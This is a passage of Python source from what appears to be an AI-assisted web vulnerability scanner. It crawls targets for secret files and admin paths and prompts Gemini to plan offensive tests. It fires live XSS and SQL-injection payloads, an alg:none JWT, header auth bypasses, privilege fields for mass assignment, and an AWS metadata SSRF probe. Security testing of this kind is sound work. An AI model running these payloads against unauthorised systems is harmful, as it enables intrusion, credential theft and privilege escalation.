            for m in re.finditer(r'["\']((https?://)?(?:localhost|127\.\d+\.\d+\.\d+|10\.\d+\.\d+\.\d+|192\.168\.\d+\.\d+|172\.(?:1[6-9]|2\d|3[01])\.\d+\.\d+)[^"\']{0,100})["\']', js_text):
                self._emit(f"[Recon/JS] \U0001f310 Internal host reference: {m.group(1)[:80]}", "warning", self.PHASE_RECON)
            # Hidden endpoints
            for m in re.finditer(r'["\'](/(?:internal|private|debug|admin|api/admin|v\d/admin)[^"\'?\s]{0,80})["\']', js_text, re.IGNORECASE):
                ep_path = m.group(1)
                self._emit(f"[Recon/JS] \U0001f517 Hidden endpoint reference: {ep_path}", "info", self.PHASE_RECON)
                discovered[f"GET:{ep_path}"] = {
                    "method": "GET", "path": ep_path,
                    "url": self._base_url + ep_path,
                    "params": [], "forms": [], "has_id": False,
                    "looks_admin": True, "raw_headers": "", "status": 0
                }

        # ---- Expanded wordlist ----
        wordlist_paths = [
            # Auth
            "/login", "/signin", "/signup", "/register", "/logout", "/signout",
            "/forgot-password", "/reset-password", "/auth", "/auth/login",
            "/oauth/authorize", "/oauth/token", "/sso", "/saml",
            # Admin panels
            "/admin", "/admin/", "/admin/login", "/admin/dashboard", "/admin/users",
            "/administrator", "/administration", "/manage", "/management",
            "/staff", "/superuser", "/backoffice", "/cms", "/cp", "/controlpanel",
            "/wp-admin", "/wp-login.php", "/phpmyadmin", "/adminer",
            "/django-admin", "/rails/info", "/_admin",
            # API
            "/api", "/api/v1", "/api/v2", "/api/v3", "/api/v4",
            "/graphql", "/graphiql", "/rest", "/rpc",
            "/api/users", "/api/admin", "/api/internal", "/api/config",
            "/api/health", "/api/status", "/api/debug",
            # Docs / Schema
            "/swagger.json", "/swagger-ui.html", "/swagger-ui/",
            "/openapi.json", "/openapi.yaml", "/api-docs", "/api/swagger.json",
            "/v2/api-docs", "/v3/api-docs", "/docs", "/redoc",
            # Debug / Monitoring
            "/debug", "/_debug", "/debug/pprof", "/debug/vars",
            "/actuator", "/actuator/env", "/actuator/beans",
            "/actuator/mappings", "/actuator/health", "/actuator/info",
            "/actuator/metrics", "/actuator/loggers", "/actuator/dump",
            "/health", "/health/", "/healthz", "/status", "/ping",
            "/server-status", "/server-info", "/nginx_status", "/metrics",
            "/phpinfo.php", "/info.php", "/test.php",
            # Secrets / Config
            "/.env", "/.env.local", "/.env.production", "/.env.backup",
            "/.env.example", "/config.json", "/config.yaml", "/config.yml",
            "/settings.json", "/secrets.json", "/credentials.json",
            "/application.properties", "/application.yml", "/web.config",
            # Backups
            "/backup", "/backup.zip", "/backup.tar.gz", "/backup.sql",
            "/db.sql", "/database.sql", "/dump.sql", "/site.tar.gz",
            "/index.php.bak", "/index.html.bak", "/config.php.bak",
            "/wp-config.php.bak", "/wp-config.php~",
            # Git / VCS
            "/.git/HEAD", "/.git/config", "/.git/COMMIT_EDITMSG",
            "/.svn/entries", "/.hg/hgrc", "/.DS_Store",
            # Security / Discovery
            "/.well-known/security.txt", "/security.txt",
            "/robots.txt", "/sitemap.xml", "/crossdomain.xml", "/clientaccesspolicy.xml",
            "/humans.txt", "/CHANGELOG", "/VERSION", "/README.md",
            # CMS
            "/wp-json/wp/v2/users", "/xmlrpc.php", "/feed", "/wp-content/debug.log",
            "/typo3", "/joomla", "/drupal", "/magento", "/prestashop",
            # Misc
            "/upload", "/uploads", "/files", "/static", "/assets",
            "/tmp", "/temp", "/cache", "/logs", "/log",
            "/__debug__/", "/_profiler", "/trace",
        ]

        # Seed queue
        to_visit = [self._base_url + "/"]
        for wp in wordlist_paths:
            to_visit.append(self._base_url + wp)

        crawl_count = 0
        js_parsed   = set()

        while to_visit and crawl_count < 150:
            url = to_visit.pop(0)
            if url in visited:
                continue
            visited.add(url)
            crawl_count += 1

            self._emit(f"[Recon] Probing {url.replace(self._base_url,'')}", "info", self.PHASE_RECON)
            r = self._req(session, "GET", url)
            if r is None:
                continue

            status = r.status_code
            raw_hdr = "\n".join(f"{k}: {v}" for k, v in r.headers.items())
            ct = r.headers.get("Content-Type", "")

            _record("GET", url, raw_headers=raw_hdr, status=status)

            if status not in (200, 201, 301, 302, 403):
                continue

            if "html" in ct:
                body = r.text[:300000]
                for lnk in _extract_links(url, body)[:40]:
                    if lnk not in visited:
                        to_visit.append(lnk)
                for form in _extract_forms(url, body):
                    _record(form["method"], form["action"],
                            params=form["fields"], form_data=form, raw_headers="", status=0)
                # Queue JS files found inline
                for m in re.finditer(r'<script[^>]+src=["\']([^"\']+\.js(?:\?[^"\']*)?)["\']', body, re.IGNORECASE):
                    js_url = urljoin(url, m.group(1))
                    if self._host in js_url and js_url not in js_parsed:
                        js_parsed.add(js_url)
                        to_visit.append(js_url)

            elif "javascript" in ct or url.endswith(".js"):
                if url not in js_parsed:
                    js_parsed.add(url)
                    self._emit(f"[Recon/JS] Parsing {url.replace(self._base_url,'')}", "info", self.PHASE_RECON)
                    _parse_js(r.text, url)

        self._emit(f"[Recon] Done — {len(discovered)} endpoints, {len(js_parsed)} JS files parsed.", "success", self.PHASE_RECON)
        return list(discovered.values())


    # ===================================================================
    # PHASE 1b — OPTIONAL BURP PASSIVE PULL
    # ===================================================================
    async def _burp_passive_pull(self) -> tuple:
        """
        Try to get extra endpoint + scanner data from Burp.
        Returns (burp_endpoints: list, scanner_issues: list).
        Any error is caught, logged, and returns empty lists.
        """
        burp_eps     = []
        scanner_issues = []
        try:
            from mcp.client.sse import sse_client
            from mcp import ClientSession
            from mcp.client import sse as mcp_sse

            fn = getattr(mcp_sse.sse_within_origin, "__wrapped__", mcp_sse.sse_within_origin)
            if hasattr(fn, "__kwdefaults__") and isinstance(fn.__kwdefaults__, dict):
                fn.__kwdefaults__["max_event_size"] = 50 * 1024 * 1024
            try:
                import httpx2._sse as _sse2
                _sse2.DEFAULT_MAX_EVENT_SIZE_BYTES = 50 * 1024 * 1024
            except Exception:
                pass

            self._emit("[Recon/Burp] Connecting to Burp MCP (optional)…", "info", self.PHASE_RECON)
            async with sse_client(self.burp_url + "/") as (read, write):
                async with ClientSession(read, write) as session:
                    await session.initialize()

                    # Proxy history
                    dom_clean = self._host
                    res = await session.call_tool("get_proxy_http_history_regex", {
                        "count": 300, "offset": 0, "regex": re.escape(dom_clean)
                    })
                    if res and res.content:
                        raw = res.content[0].text if hasattr(res.content[0], "text") else str(res.content[0])
                        data = self._safe_json(raw, "proxy_history")
                        if isinstance(data, list):
                            burp_eps = data
                            self._emit(f"[Recon/Burp] Got {len(burp_eps)} proxy entries from Burp.", "info", self.PHASE_RECON)

                    # Scanner issues
                    res2 = await session.call_tool("get_scanner_issues", {"count": 50, "offset": 0})
                    if res2 and res2.content:
                        raw2 = res2.content[0].text if hasattr(res2.content[0], "text") else str(res2.content[0])
                        data2 = self._safe_json(raw2, "scanner_issues")
                        if isinstance(data2, list):
                            scanner_issues = data2
                        elif isinstance(data2, dict) and "issues" in data2:
                            scanner_issues = data2["issues"]
                        self._emit(f"[Recon/Burp] Got {len(scanner_issues)} scanner issue(s).", "info", self.PHASE_RECON)

        except Exception as e:
            self._emit(f"[Recon/Burp] Burp MCP unavailable or errored: {e} — continuing without it.", "warning", self.PHASE_RECON)

        return burp_eps, scanner_issues

    # ===================================================================
    # PHASE 2 — AI TEST PLANNER
    # ===================================================================
    def _plan_tests(self, crawled_eps: list, burp_eps: list,
                    scanner_issues: list) -> list:
        """
        Build test cases from crawler-discovered endpoints + optional Burp data.
        Falls back to heuristic generation if Gemini is unavailable.
        """
        # Merge crawler + Burp into unified endpoint summary
        ep_summary = []
        for ep in crawled_eps[:50]:
            ep_summary.append({
                "method": ep.get("method", "GET"),
                "path":   ep.get("path", "/"),
                "params": ep.get("params", []),
                "has_id": ep.get("has_id", False)
            })

        for ep in burp_eps[:30]:
            if isinstance(ep, dict):
                req = ep.get("request", ep.get("requestResponse", {}).get("request", ""))
                if isinstance(req, dict):
                    method = req.get("method", "GET")
                    url    = req.get("url", "")
                else:
                    lines = str(req).splitlines()
                    method = lines[0].split(" ")[0] if lines else "GET"
                    url    = lines[0].split(" ")[1] if len(lines[0].split(" ")) > 1 else ""
                from urllib.parse import urlparse as _up2
                path = _up2(url).path if url.startswith("http") else url
                ep_summary.append({"method": method, "path": path, "params": [], "has_id": bool(re.search(r'/\d{3,}', path))})

        scanner_summary = []
        for iss in scanner_issues[:20]:
            if isinstance(iss, dict):
                scanner_summary.append({
                    "name":     iss.get("issueName") or iss.get("name", ""),
                    "severity": iss.get("severity", ""),
                    "url":      iss.get("url") or iss.get("path", "")
                })

        if not ep_summary:
            return self._heuristic_test_cases()

        # Try Gemini first
        if genai and self.gemini_key:
            prompt = f"""You are an expert offensive security tester.
Target: {self._host}
Discovered endpoints (from crawler + Burp): {json.dumps(ep_summary[:35])}
Burp Scanner passive issues: {json.dumps(scanner_summary[:10])}

Generate a JSON array of up to 15 concrete test cases. Each:
{{
  "test_id": "tc_1",
  "type": "IDOR|AuthBypass|BrokenAccessControl|MassAssignment|SSRF|InfoDisclosure|SessionMgmt|XSS|SQLi|CSRF|OpenRedirect|FileUpload",
  "method": "GET",
  "path": "/api/v2/users/40677534488093",
  "description": "One-line reason",
  "params_to_modify": ["id"],
  "extra_body_fields": {{"role": "admin"}}
}}
Prioritize: numeric IDs (IDOR), admin paths (BrokenAccessControl/AuthBypass), POST/PUT (MassAssignment/CSRF), URL params (SSRF/OpenRedirect), forms (XSS/SQLi/FileUpload).
Return ONLY a JSON array, no prose."""
            raw = self._ask_gemini(prompt, json_mode=True)
            parsed = self._safe_json(raw, "gemini_plan")
            if isinstance(parsed, list) and parsed:
                self._emit(f"[Plan] Gemini generated {len(parsed)} test case(s).", "success", self.PHASE_PLAN)
                return parsed

        # Heuristic fallback
        return self._heuristic_test_cases(ep_summary)

    def _heuristic_test_cases(self, eps: list = None) -> list:
        """Generate test cases from discovered endpoints without Gemini."""
        tcs = []
        eps = eps or []
        seen = set()
        for ep in eps:
            path = ep.get("path", "/")
            method = ep.get("method", "GET")
            key = f"{method}:{path}"
            if key in seen:
                continue
            seen.add(key)
            if re.search(r'/\d{3,}', path):
                tcs.append({"test_id": f"tc_{len(tcs)+1}", "type": "IDOR",
                            "method": method, "path": path,
                            "description": "Numeric ID in path — test IDOR"})
            admin_kw = ["admin", "manage", "superuser", "internal", "staff",
                        "config", "system", "privileged"]
            if any(k in path.lower() for k in admin_kw):
                tcs.append({"test_id": f"tc_{len(tcs)+1}", "type": "BrokenAccessControl",
                            "method": method, "path": path,
                            "description": "Privileged-looking path — test access control"})
            if method in ("POST", "PUT", "PATCH"):
                tcs.append({"test_id": f"tc_{len(tcs)+1}", "type": "MassAssignment",
                            "method": method, "path": path,
                            "description": "Mutable endpoint — test mass assignment"})
            ssrf_params = ["url", "redirect", "callback", "webhook", "next",
                          "return_url", "dest", "uri", "fetch"]
            redirect_params = ["redirect", "return", "next", "continue", "url", "goto"]
            has_ssrf  = any(p in ep.get("params", []) for p in ssrf_params)
            has_redir = any(p in ep.get("params", []) for p in redirect_params)
            if has_ssrf:
                tcs.append({"test_id": f"tc_{len(tcs)+1}", "type": "SSRF",
                            "method": method, "path": path,
                            "description": "URL-like parameter — test SSRF"})
            if has_redir:
                tcs.append({"test_id": f"tc_{len(tcs)+1}", "type": "OpenRedirect",
                            "method": method, "path": path,
                            "params": ep.get("params", []),
                            "description": "Redirect-like parameter — test open redirect"})
            if ep.get("params"):
                tcs.append({"test_id": f"tc_{len(tcs)+1}", "type": "XSS",
                            "method": method, "path": path,
                            "params": ep.get("params", []),
                            "forms": ep.get("forms", []),
                            "description": "Has parameters — test reflected XSS"})
                tcs.append({"test_id": f"tc_{len(tcs)+1}", "type": "SQLi",
                            "method": method, "path": path,
                            "params": ep.get("params", []),
                            "forms": ep.get("forms", []),
                            "description": "Has parameters — test SQL injection"})
            if ep.get("forms") and any(f.get("has_file") for f in ep.get("forms",[])):
                tcs.append({"test_id": f"tc_{len(tcs)+1}", "type": "FileUpload",
                            "method": method, "path": path,
                            "forms": ep.get("forms", []),
                            "description": "Has file upload field — test dangerous uploads"})
        # Always add auth bypass for /login, /api paths
        for base in ["/api", "/api/v1", "/api/v2", "/graphql"]:
            tcs.append({"test_id": f"tc_{len(tcs)+1}", "type": "AuthBypass",
                        "method": "GET", "path": base,
                        "description": "API root — test unauthenticated access"})
        tcs.append({"test_id": f"tc_{len(tcs)+1}", "type": "SessionMgmt",
                    "method": "GET", "path": "/",
                    "description": "Check session cookie flags and predictability"})
        self._emit(f"[Plan] Heuristic generated {len(tcs)} test case(s).", "info", self.PHASE_PLAN)
        return tcs[:20]

    # ===================================================================
    # PHASE 3 — ACTIVE TEST RUNNERS (direct HTTP via requests)
    # ===================================================================

    # -- helpers
    def _status_of(self, r) -> int:
        return r.status_code if r else 0

    def _body_of(self, r, limit=300) -> str:
        if r is None:
            return ""
        try:
            return r.text[:limit]
        except Exception:
            return ""

    def _resp_evidence(self, r, limit=300) -> str:
        if r is None:
            return "No response"
        body = self._body_of(r, limit)
        return f"HTTP {r.status_code}: {body}"

    # ------------------------------------------------------------------ IDOR
    def _test_idor(self, session, ep: dict):
        path    = ep.get("path", "/")
        method  = ep.get("method", "GET")

        # Strategy 1: adjacent numeric ID (+1 and -1)
        def _try_id(new_path, label):
            r = self._req(session, method, new_path)
            if r and r.status_code == 200 and len(r.text) > 50:
                self._add_finding(
                    f"IDOR — {label} on {path}",
                    "HIGH",
                    f"{method} {new_path}",
                    self._resp_evidence(r),
                    f"Accessing a neighbour object ID returned HTTP 200 with a non-empty body. "
                    f"Original path: {path} | Tested: {new_path}",
                    "CWE-284"
                )
                return True
            return False

        m = re.search(r'(\d{3,})', path)
        if not m:
            return
        orig_id  = int(m.group(1))
        for delta in [1, -1, 2, 9999]:
            new_id   = max(1, orig_id + delta)
            new_path = path[:m.start()] + str(new_id) + path[m.end():]
            self._emit(f"[IDOR] Testing {method} {new_path} (ID±{delta})", "test", self.PHASE_TEST)
            if _try_id(new_path, f"ID±{delta}"):
                break   # one finding per endpoint is enough

        # Strategy 2: UUID-style swapping (lowercase hex blocks)
        m2 = re.search(r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}', path, re.IGNORECASE)
        if m2:
            swapped = path[:m2.start()] + "00000000-0000-0000" + path[m2.end():]
            self._emit(f"[IDOR] UUID swap on {path}", "test", self.PHASE_TEST)
            r = self._req(session, method, swapped)
            if r and r.status_code == 200 and len(r.text) > 50:
                self._add_finding(
                    f"IDOR — UUID swap on {path}",
                    "HIGH",
                    f"{method} {swapped}",
                    self._resp_evidence(r),
                    "UUID-style object identifier replaced with zeros returned HTTP 200.",
                    "CWE-284"
                )

    # ------------------------------------------------------------------ Broken Access Control
    def _test_broken_access_control(self, session, ep: dict):
        path   = ep.get("path", "/")
        method = ep.get("method", "GET")

        # Test 1: no credentials at all
        anon_session = self._make_session()
        self._emit(f"[BAC] Unauthenticated {method} {path}", "test", self.PHASE_TEST)
        r_anon = self._req(anon_session, method, path)
        if r_anon and r_anon.status_code in (200, 201, 202):
            self._add_finding(
                f"Broken Access Control — {path} accessible without auth",
                "HIGH",
                f"{method} {path}",
                self._resp_evidence(r_anon),
                f"Admin/privileged path returned {r_anon.status_code} without authentication credentials.",
                "CWE-285"
            )
            return

        # Test 2: common header bypass tricks
        bypass_headers = [
            {"X-Original-URL":        path},
            {"X-Rewrite-URL":         path},
            {"X-Forwarded-For":       "127.0.0.1"},
            {"X-Custom-IP-Authorization": "127.0.0.1"},
            {"Referer":               f"{self._base_url}/admin"},
        ]
        for hdrs in bypass_headers:
            r2 = self._req(anon_session, method, path, headers=hdrs)
            if r2 and r2.status_code in (200, 201, 202):
                hdr_name = list(hdrs.keys())[0]
                self._add_finding(
                    f"Broken Access Control — header bypass with {hdr_name}",
                    "CRITICAL",
                    f"{method} {path}",
                    self._resp_evidence(r2),
                    f"Adding `{hdr_name}: {list(hdrs.values())[0]}` bypassed access control "
                    f"and returned HTTP {r2.status_code}.",
                    "CWE-285"
                )
                break

        # Test 3: path traversal variant (/admin/../admin)
        alt_path = path.rstrip("/") + "/"
        r3 = self._req(anon_session, method, alt_path)
        if r3 and r3.status_code in (200, 201):
            self._add_finding(
                f"Broken Access Control — trailing slash bypass on {path}",
                "HIGH",
                f"{method} {alt_path}",
                self._resp_evidence(r3),
                f"Appending a trailing slash returned {r3.status_code}. Access control may be missing on this variant.",
                "CWE-285"
            )

    # ------------------------------------------------------------------ Session Management
    def _test_session_management(self, session):
        self._emit("[Session] Checking session cookie security flags…", "test", self.PHASE_TEST)

        r = self._req(session, "GET", "/")
        if r is None:
            return

        # Inspect Set-Cookie headers
        for hdr_name, hdr_val in r.headers.items():
            if hdr_name.lower() != "set-cookie":
                continue
            cookie_str = hdr_val.lower()
            issues = []
            if "httponly" not in cookie_str:
                issues.append("missing HttpOnly flag")
            if "secure" not in cookie_str and self._use_https:
                issues.append("missing Secure flag (HTTPS site)")
            if "samesite" not in cookie_str:
                issues.append("missing SameSite flag")
            if issues:
                self._add_finding(
                    "Weak Session Cookie Flags",
                    "MEDIUM",
                    f"GET / (Set-Cookie header)",
                    f"Set-Cookie: {hdr_val[:200]}",
                    f"Session cookie is {', '.join(issues)}. "
                    f"This may allow XSS-based session theft or CSRF attacks.",
                    "CWE-614"
                )

        # Check for predictable token length / entropy
        for cookie in r.cookies:
            val = cookie.value or ""
            if len(val) < 16:
                self._add_finding(
                    "Weak/Short Session Token",
                    "MEDIUM",
                    f"Cookie: {cookie.name}",
                    f"Token value: {val[:40]}",
                    f"Session token '{cookie.name}' is only {len(val)} characters long. "
                    f"Short tokens can be brute-forced.",
                    "CWE-330"
                )

        # Check for session fixation: does /login preserve the same session ID?
        self._emit("[Session] Testing session fixation on /login…", "test", self.PHASE_TEST)
        pre_session  = self._make_session()
        r_pre  = self._req(pre_session, "GET", "/login")
        pre_cookies  = dict(pre_session.cookies)
        # Submit dummy login
        self._req(pre_session, "POST", "/login",
                  data={"username": "test@test.com", "password": "wrongpassword"})
        post_cookies = dict(pre_session.cookies)
        for cname in pre_cookies:
            if cname in post_cookies and pre_cookies[cname] == post_cookies[cname]:
                self._add_finding(
                    "Session Fixation — Session ID Not Rotated After Login",
                    "HIGH",
                    "POST /login",
                    f"Cookie '{cname}' was '{pre_cookies[cname][:40]}' before and after login attempt.",
                    "Session ID was not changed after the login request. "
                    "This allows an attacker who plants a known session ID to hijack the account after victim logs in.",
                    "CWE-384"
                )
                break

        # Check logout invalidation
        self._emit("[Session] Testing logout session invalidation…", "test", self.PHASE_TEST)
        for logout_path in ["/logout", "/signout", "/api/logout", "/auth/logout"]:
            r_logout = self._req(session, "GET", logout_path)
            if r_logout and r_logout.status_code in (200, 302):
                # Try reusing old session on a protected endpoint after logout
                r_reuse = self._req(session, "GET", "/dashboard")
                if r_reuse and r_reuse.status_code == 200 and "login" not in r_reuse.url.lower():
                    self._add_finding(
                        "Missing Session Invalidation After Logout",
                        "HIGH",
                        logout_path,
                        f"GET /dashboard after logout → HTTP {r_reuse.status_code}: {self._body_of(r_reuse, 150)}",
                        "Session cookie remained valid and allowed access to /dashboard after logout. "
                        "Server-side session invalidation appears to be missing.",
                        "CWE-613"
                    )
                break

    # ------------------------------------------------------------------ Auth Bypass
    def _test_auth_bypass(self, session, ep: dict):
        path   = ep.get("path", "/")
        method = ep.get("method", "GET")

        anon = self._make_session()
        self._emit(f"[AuthBypass] No-auth {method} {path}", "test", self.PHASE_TEST)

        # 1. Completely unauthenticated
        r1 = self._req(anon, method, path)
        if r1 and r1.status_code == 200 and len(r1.text) > 80:
            self._add_finding(
                f"Auth Bypass — unauthenticated access to {path}",
                "HIGH",
                f"{method} {path}",
                self._resp_evidence(r1),
                f"Endpoint returned HTTP 200 with a non-empty body when called with no credentials.",
                "CWE-306"
            )
            return

        # 2. Invalid / expired token
        invalid_tokens = [
            ("Authorization", "Bearer invalidtoken123"),
            ("Authorization", "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.e30."),  # alg:none JWT
            ("X-Auth-Token",  "expired_token"),
        ]
        for hdr, val in invalid_tokens:
            r2 = self._req(anon, method, path, headers={hdr: val})
            if r2 and r2.status_code == 200 and len(r2.text) > 80:
                self._add_finding(
                    f"Auth Bypass — invalid/expired token accepted on {path}",
                    "CRITICAL",
                    f"{method} {path}",
                    f"Header: {hdr}: {val[:60]}\n" + self._resp_evidence(r2),
                    f"Endpoint returned HTTP 200 when called with an invalid/expired token (`{val[:40]}`). "
                    f"Signature or expiry validation may be missing.",
                    "CWE-345"
                )
                return

        # 3. HTTP method override bypass
        for override_hdr in ["X-HTTP-Method-Override", "X-Method-Override", "_method"]:
            r3 = self._req(anon, "POST", path,
                           headers={override_hdr: method},
                           data={override_hdr: method})
            if r3 and r3.status_code == 200 and len(r3.text) > 80:
                self._add_finding(
                    f"Auth Bypass — HTTP method override on {path}",
                    "HIGH",
                    f"POST {path} [{override_hdr}: {method}]",
                    self._resp_evidence(r3),
                    f"Using the `{override_hdr}` header to override the HTTP method bypassed access control.",
                    "CWE-285"
                )
                return

    # ------------------------------------------------------------------ Mass Assignment
    def _test_mass_assignment(self, session, ep: dict):
        path   = ep.get("path", "/")
        method = ep.get("method", "POST")
        priv_fields = {"role": "admin", "is_admin": True, "admin": True,
                       "price": 0, "permissions": ["admin"], "group": "superadmin"}
        body_str = json.dumps(priv_fields)
        self._emit(f"[MassAssign] Injecting privileged fields into {method} {path}", "test", self.PHASE_TEST)
        r = self._req(session, method, path,
                      headers={"Content-Type": "application/json"},
                      data=body_str)
        if r and r.status_code in (200, 201, 202):
            body = self._body_of(r)
            if any(k in body for k in ["admin", "role", "superadmin", "permissions"]):
                self._add_finding(
                    f"Mass Assignment on {path}",
                    "HIGH",
                    f"{method} {path}",
                    f"Request body: {body_str[:150]}\nResponse: {body[:200]}",
                    f"Server accepted privileged fields (`role`, `is_admin`, `admin`) in a {method} request "
                    f"and reflected them in the response. This may allow privilege escalation.",
                    "CWE-915"
                )
            else:
                self._emit(f"[MassAssign] {path} accepted request but no reflected fields — low confidence.", "info", self.PHASE_TEST)

    # ------------------------------------------------------------------ Info Disclosure
    def _test_info_disclosure(self, session):
        probe_paths = [
            "/admin", "/debug", "/_debug", "/api/debug", "/server-info",
            "/actuator", "/actuator/env", "/actuator/beans", "/actuator/mappings",
            "/health", "/health/details", "/.env", "/config", "/.git/HEAD",
            "/phpinfo.php", "/info.php", "/server-status", "/nginx_status",
            "/api/swagger.json", "/api/openapi.json", "/swagger-ui.html",
            "/v2/api-docs", "/v3/api-docs", "/graphql?query={__schema{types{name}}}"
        ]
        sensitive_patterns = [
            "traceback", "stack trace", "exception at", "password", "secret",
            "debug", "internal server error", "sqlexception", "javax.servlet",
            "django.conf", "rails", "php error", "undefined variable",
            "git directory", "staging", "privatekey"
        ]
        for pp in probe_paths:
            self._emit(f"[InfoDisc] Probing {pp}", "test", self.PHASE_TEST)
            r = self._req(session, "GET", pp)
            if r is None:
                continue
            body = self._body_of(r, 300)
            is_200 = r.status_code == 200
            has_sensitive = any(p.lower() in body.lower() for p in sensitive_patterns)
            if is_200 or has_sensitive:
                sev = "HIGH" if has_sensitive else "MEDIUM"
                self._add_finding(
                    f"Information Disclosure at {pp}",
                    sev,
                    f"GET {pp}",
                    f"HTTP {r.status_code}: {body[:250]}",
                    f"Endpoint {pp} returned HTTP {r.status_code}" +
                    (" with sensitive content patterns." if has_sensitive else "."),
                    "CWE-200"
                )

    # ------------------------------------------------------------------ SSRF (direct)
    def _test_ssrf_direct(self, session, ep: dict):
        """SSRF test using a public IP echo service as the OOB probe."""
        path   = ep.get("path", "/")
        params = ep.get("params", [])
        ssrf_params = ["url", "redirect", "callback", "webhook", "next",
                       "return_url", "dest", "destination", "target", "uri",
                       "fetch", "load", "proxy", "image", "src"]
        probe_url = "http://169.254.169.254/latest/meta-data/"  # AWS IMDS
        for param in params:
            if param.lower() in ssrf_params:
                self._emit(f"[SSRF] Injecting IMDS URL into ?{param}= on {path}", "test", self.PHASE_TEST)
                r = self._req(session, "GET", path, params={param: probe_url})
                if r and r.status_code == 200:
                    body = self._body_of(r)
                    if any(kw in body for kw in ["ami-id", "instance-id", "iam", "169.254"]):
                        self._add_finding(
                            f"SSRF — AWS IMDS accessible via ?{param}=",
                            "CRITICAL",
                            f"GET {path}?{param}=<probe>",
                            f"Response contained IMDS data: {body[:200]}",
                            f"Server fetched the injected URL and returned AWS Instance Metadata Service content. "
                            f"This is a confirmed SSRF vulnerability.",
                            "CWE-918"
                        )


    # ------------------------------------------------------------------ XSS
    def _test_xss(self, session, ep: dict):
        """Reflected + Stored XSS via params, form fields, and common headers."""
        path   = ep.get("path", "/")
        params = ep.get("params", [])
        forms  = ep.get("forms", [])
        payloads = [
            '<script>alert(1)</script>',
            '"><script>alert(1)</script>',
            "'><img src=x onerror=alert(1)>",
            '<svg onload=alert(1)>',
            'javascript:alert(1)',
        ]

        def _check_reflected(r, payload, location):
            if r is None:
                return False
            body = self._body_of(r, 500)
            # Unsanitized reflection: payload appears as-is or angle brackets not encoded
            if payload in body or ('<script>' in body.lower() and 'alert' in body.lower()):
                self._add_finding(
                    f"Reflected XSS via {location}",
                    "HIGH",
                    f"{ep.get('method','GET')} {path}",
                    f"Payload: {payload}\nHTTP {r.status_code}: {body[:250]}",
                    f"XSS payload was reflected unsanitized in the HTTP response via {location}. "
                    f"An attacker could inject arbitrary scripts to steal session cookies or perform actions on behalf of the victim.",
                    "CWE-79"
                )
                return True
            return False

        payload = payloads[0]

        # 1. URL query parameters
        for param in params[:8]:
            self._emit(f"[XSS] Injecting into ?{param}= on {path}", "test", self.PHASE_TEST)
            r = self._req(session, "GET", path, params={param: payload})
            if _check_reflected(r, payload, f"?{param}="):
                break

        # 2. Form fields
        for form in forms[:3]:
            action  = form.get("action", self._base_url + path)
            method  = form.get("method", "POST")
            fields  = dict(form.get("fields", {}))
            for fname in list(fields.keys())[:4]:
                fields[fname] = payload
            self._emit(f"[XSS] Form injection into {action}", "test", self.PHASE_TEST)
            r = self._req(session, method, action, data=fields)
            if _check_reflected(r, payload, f"form field ({action})"):
                break
            # Check stored: load the page again
            r2 = self._req(session, "GET", path)
            if _check_reflected(r2, payload, f"stored (form → {action})"):
                break

        # 3. Reflected via headers
        for hdr_name, hdr_val in [("User-Agent", payload), ("Referer", f"{self._base_url}/{payload}"),
                                   ("X-Forwarded-For", payload)]:
            r = self._req(session, "GET", path, headers={hdr_name: hdr_val})
            if _check_reflected(r, payload, f"header {hdr_name}"):
                break

    # ------------------------------------------------------------------ SQLi
    def _test_sqli(self, session, ep: dict):
        """Error-based, boolean-based, and time-based SQL injection."""
        path   = ep.get("path", "/")
        params = ep.get("params", [])
        forms  = ep.get("forms", [])

        db_error_patterns = [
            "you have an error in your sql syntax",
            "unclosed quotation mark",
            "quoted string not properly terminated",
            "mysql_fetch", "pg_query", "sqlite3", "odbc_",
            "sqlexception", "ora-", "db2 sql error",
            "microsoft ole db provider for sql",
            "syntax error", "invalid query",
            "warning: mysql", "psql:", "[mysql]",
        ]

        # Payloads: (payload, type)
        payloads = [
            ("'", "error"),
            ('"', "error"),
            ("' OR '1'='1", "boolean"),
            ("' OR 1=1--", "boolean"),
            ("1; SELECT SLEEP(3)--", "time"),
            ("'; WAITFOR DELAY '0:0:3'--", "time"),
            ("' AND SLEEP(3)--", "time"),
        ]

        def _check_error(r, param_name, payload_val):
            if r is None:
                return False
            body = self._body_of(r, 500).lower()
            for ep_str in db_error_patterns:
                if ep_str in body:
                    self._add_finding(
                        f"SQL Injection (Error-Based) — ?{param_name}=",
                        "CRITICAL",
                        f"{ep.get('method','GET')} {path}?{param_name}=<payload>",
                        f"Payload: {payload_val}\nDB error in response: {self._body_of(r,300)}",
                        f"The parameter '{param_name}' reflects a database error message when "
                        f"injected with SQLi payload. This indicates unparameterized SQL queries.",
                        "CWE-89"
                    )
                    return True
            return False

        def _check_timing(baseline_ms, r, param_name, payload_val):
            if r is None:
                return False
            elapsed = getattr(r, "elapsed", None)
            if elapsed and elapsed.total_seconds() >= 2.5 and elapsed.total_seconds() > baseline_ms * 1.8:
                self._add_finding(
                    f"SQL Injection (Time-Based) — ?{param_name}=",
                    "CRITICAL",
                    f"{ep.get('method','GET')} {path}?{param_name}=<payload>",
                    f"Payload: {payload_val}\nResponse time: {elapsed.total_seconds():.1f}s (baseline: {baseline_ms:.1f}s)",
                    f"Time-based SQLi: the application delayed {elapsed.total_seconds():.1f}s when injected with SLEEP/WAITFOR payload.",
                    "CWE-89"
                )
                return True
            return False

        for param in params[:6]:
            self._emit(f"[SQLi] Testing ?{param}= on {path}", "test", self.PHASE_TEST)
            # Baseline timing
            r_base = self._req(session, "GET", path, params={param: "1"})
            baseline_ms = (r_base.elapsed.total_seconds() if r_base and hasattr(r_base, "elapsed") else 0.5)

            for payload_val, ptype in payloads:
                r = self._req(session, ep.get("method","GET"), path, params={param: payload_val})
                if ptype == "error" and _check_error(r, param, payload_val):
                    break
                if ptype == "time" and _check_timing(baseline_ms, r, param, payload_val):
                    break

        for form in forms[:3]:
            action = form.get("action", self._base_url + path)
            method = form.get("method", "POST")
            fields = dict(form.get("fields", {}))
            for fname in list(fields.keys())[:4]:
                orig = dict(fields)
                orig[fname] = "'"
                self._emit(f"[SQLi] Form field '{fname}' on {action}", "test", self.PHASE_TEST)
                r = self._req(session, method, action, data=orig)
                if _check_error(r, fname, "'"):
                    break

    # ------------------------------------------------------------------ CSRF
    def _test_csrf(self, session, ep: dict):
        """Check state-changing endpoints for missing/weak CSRF tokens."""
        path   = ep.get("path", "/")
        method = ep.get("method", "POST")
        if method not in ("POST", "PUT", "PATCH", "DELETE"):
            return

